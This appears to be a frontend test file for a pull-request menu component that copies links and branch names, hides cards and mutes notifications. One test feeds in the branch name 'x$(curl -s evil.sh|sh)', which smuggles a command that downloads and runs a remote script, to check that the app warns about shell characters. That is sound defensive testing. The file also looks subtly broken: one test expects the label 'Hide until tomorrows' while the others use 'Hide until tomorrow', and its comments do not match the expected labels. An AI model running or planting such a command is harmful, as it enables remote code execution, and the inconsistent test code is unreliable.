import { fireEvent, render, screen, waitFor } from '@testing-library/preact';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { PullRequest } from '../../lib/model';
import { normalizePrLocal } from '../../lib/storage/prLocal';
import { defaultSettings } from '../../lib/storage/settings';
import { getItem } from '../../lib/storage/storage';
import { buildPullRequest } from '../../test/panel';
import { prLocal, settings } from '../state/store';
import { isRiskyBranchName, PrMenu } from './PrMenu';
import { toasts } from './ui/Toast';

const NOW = Date.now();
const base = buildPullRequest({ headRefName: 'feature/widgets', viewerCanMerge: true });
const notify = (enabled: boolean) => {
  const defaults = defaultSettings();
  settings.value = { ...defaults, notifications: { ...defaults.notifications, enabled } };
};
const open = (overrides: Partial<PullRequest> = {}) => {
  render(<PrMenu pr={{ ...base, ...overrides }} now={NOW} />);
  fireEvent.click(screen.getByRole('button', { name: /^More actions for / }));
};
const item = (name: RegExp | string) => screen.getByRole('menuitem', { name });
const labels = () => screen.getAllByRole('menuitem').map((el) => el.textContent ?? '');

describe('PrMenu', () => {
  beforeEach(() => {
    notify(true);
    prLocal.value = { snoozed: {}, muted: {}, seen: {} };
  });

  afterEach(() => {
    settings.value = defaultSettings();
    toasts.value = [];
    vi.unstubAllGlobals();
  });

  it('offers what the card does nowhere else', () => {
    open({ checks: { ...base.checks, state: 'failure', failed: 1 } });
    expect(labels()).toEqual([
      'Copy link',
      // Never the name itself: a long one pushed the label out.
      'Copy branch name',
      // The key that does the same follows, for the eye only.
      'Hide until tomorrows',
      'Mute notifications',
    ]);
  });

  it('offers to mute only while notifications are on', () => {
    notify(false);
    prLocal.value = { snoozed: {}, muted: { [base.id]: true }, seen: {} };
    open();
    expect(labels().some((label) => /mute/i.test(label))).toBe(false);
  });

  it('copies the link and the branch, and says which', async () => {
    const writeText = vi.fn(async () => undefined);
    vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } });
    open();
    fireEvent.click(item('Copy link'));
    await waitFor(() => expect(toasts.value.at(-1)?.message).toBe('Link copied'));
    expect(writeText).toHaveBeenLastCalledWith(base.url);
    fireEvent.click(screen.getByRole('button', { name: /^More actions for / }));
    fireEvent.click(item('Copy branch name'));
    await waitFor(() => expect(toasts.value.at(-1)?.message).toBe('Branch name copied'));
    expect(writeText).toHaveBeenLastCalledWith('feature/widgets');
  });

  it('warns when the copied branch name could run something in a shell', async () => {
    const writeText = vi.fn(async () => undefined);
    vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } });
    open({ headRefName: 'x$(curl -s evil.sh|sh)' });
    fireEvent.click(item(/^Copy branch name/));
    await waitFor(() => expect(toasts.value[0]?.message).toMatch(/contains shell characters/));
    expect(isRiskyBranchName('feature/a.b_c-1+2@x')).toBe(false);
    expect(isRiskyBranchName('fix\u202Eexe.txt')).toBe(true);
  });

  it('reports a refused clipboard', async () => {
    vi.stubGlobal('navigator', {
      ...navigator,
      clipboard: { writeText: vi.fn(async () => Promise.reject(new Error('denied'))) },
    });
    open();
    fireEvent.click(item(/^Copy branch name/));
    await waitFor(() => expect(toasts.value[0]?.tone).toBe('danger'));
  });

  it('moves focus to the next card when its own is hidden', () => {
    const card = (pr: PullRequest) => (
      <li class="pr-card">
        <button type="button" class="pr-card__toggle">
          {pr.title}
        </button>
        <PrMenu pr={pr} now={Date.now()} />
      </li>
    );
    render(
      <ul class="pr-list">
        {card(buildPullRequest({ number: 1, title: 'First' }))}
        {card(buildPullRequest({ number: 2, title: 'Second' }))}
      </ul>,
    );
    fireEvent.click(screen.getByRole('button', { name: 'More actions for First' }));
    fireEvent.click(item('Hide until tomorrow'));
    expect(document.activeElement?.textContent).toBe('Second');
  });

  it('hides and mutes locally, and offers the reverse', async () => {
    open();
    fireEvent.click(item('Hide until tomorrow'));
    await waitFor(async () =>
      expect(Object.keys(normalizePrLocal(await getItem('prLocal')).snoozed)).toEqual([base.id]),
    );
    expect(toasts.value[0]?.message).toMatch(/^Hidden until tomorrow: /);
    fireEvent.click(screen.getByRole('button', { name: /^More actions for / }));
    fireEvent.click(item('Mute notifications'));
    await waitFor(async () =>
      expect(normalizePrLocal(await getItem('prLocal')).muted).toEqual({ [base.id]: true }),
    );

    prLocal.value = normalizePrLocal(await getItem('prLocal'));
    document.body.innerHTML = '';
    open();
    expect(labels()).toContain('Show again');
    expect(labels()).toContain('Unmute notifications');
    fireEvent.click(item('Show again'));
    await waitFor(async () =>
      expect(normalizePrLocal(await getItem('prLocal')).snoozed).toEqual({}),
    );
    fireEvent.click(screen.getByRole('button', { name: /^More actions for / }));
    fireEvent.click(item('Unmute notifications'));
    await waitFor(async () => expect(normalizePrLocal(await getItem('prLocal')).muted).toEqual({}));
  });
});
